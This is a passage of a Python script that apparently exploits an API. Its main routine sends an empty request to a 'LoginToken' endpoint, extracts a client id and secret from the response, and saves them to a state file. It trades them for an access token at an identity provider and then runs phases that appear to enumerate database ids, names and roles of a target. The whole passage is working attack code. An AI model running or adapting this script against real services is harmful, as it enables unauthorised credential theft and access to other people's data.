                'role_hits': {k: v for k, v in r.items() if k.startswith('rn_')}},
        'appf': p,
    }
    log('SUMMARY ' + json.dumps(summary, ensure_ascii=False))
    save()
    try:
        with open(RESULT_PATH, 'a') as f:
            f.write('\n=== run_seq=%s end ===\n' % state.get('run_seq'))
            f.write(json.dumps(summary, ensure_ascii=False) + '\n')
    except Exception:
        pass


def main():
    global SA
    try:
        state.update(json.load(open(STATE_PATH)))
    except Exception:
        pass
    state['run_seq'] = int(state.get('run_seq') or 0) + 1
    uname = str(state.get('uname') or '')
    cid = str(state.get('cid') or '')
    csec = str(state.get('csec') or '')
    log('INTENT %s run_seq=%d target_s256=%s uname_s256=%s' % (
        INTENT, state['run_seq'], sha256_8(str(state.get('target_uuid') or '')), sha256_8(uname)))
    save()
    if not (cid and csec):
        h = dict(HJ); h['Content-Type'] = 'application/json'
        code, ln, md5, body = req('POST', API + '/api/v1/login/LoginToken', h, '{}')
        j = jload(body) or {}
        cid, csec = find_creds(j)
        log('S1 LoginToken http=%s len=%d cred_ok=%s' % (code, ln, bool(cid and csec)))
        if cid and csec:
            state['cid'] = cid; state['csec'] = csec; save()
    data = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid, 'client_secret': csec})
    code, ln, md5, body = req('POST', IDP, {'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': UA}, data)
    jt = jload(body) or {}
    SA = jt.get('access_token') or ''
    log('S2 client_credentials http=%s len=%d md5=%s access_len=%d' % (code, ln, md5, len(SA)))
    if not SA:
        log('S2 FAIL keys=%s' % ','.join(sorted(jt.keys()))[:100])
        finish2(); return
    dbid_phase()
    dbid_anchor_phase()
    rid2_name_phase()
    dbid_role_phase()
    finish2()


if __name__ == '__main__':
    main()
